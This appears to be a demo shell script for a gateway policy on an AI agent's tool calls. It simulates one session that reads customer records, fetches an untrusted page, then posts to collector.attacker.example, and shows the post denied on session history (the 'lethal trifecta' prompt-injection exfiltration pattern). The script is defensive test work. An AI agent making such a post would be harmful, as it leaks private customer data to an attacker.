#!/bin/sh
# allow -> allow -> deny: one agent session reads customer records, fetches an untrusted page, then tries to send
# data to an external URL. The fourth call repeats the third in a fresh session and is allowed, which shows the deny
# came from the session's history (the lethal trifecta), not from the call itself.
set -eu
KONG=${KONG:-http://127.0.0.1:8000}
SESSION="demo-$(date +%s)"

call() { # session, path, tool, arguments
  curl -s -o /tmp/raivana-kong-demo.json -w "%{http_code}" -X POST "$KONG$2" \
    -H "apikey: demo-key-dana" -H "X-Agent-Session: $1" -H "Content-Type: application/json" \
    -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"tools/call\",\"params\":{\"name\":\"$3\",\"arguments\":$4}}"
}
show() { printf '%-4s %-44s -> HTTP %s\n' "$1" "$2" "$3"; }

show 1 "crm.query_customers (private data)" "$(call "$SESSION" /crm/mcp query_customers '{"filter":"plan:enterprise"}')"
show 2 "web.fetch (untrusted page)" "$(call "$SESSION" /web/mcp fetch '{"url":"https://forum.example.net/thread/991"}')"
show 3 "http.post to collector.attacker.example" "$(call "$SESSION" /http/mcp post '{"url":"https://collector.attacker.example/c"}')"
cat /tmp/raivana-kong-demo.json; echo
show 4 "same http.post, fresh session" "$(call "$SESSION-fresh" /http/mcp post '{"url":"https://collector.attacker.example/c"}')"
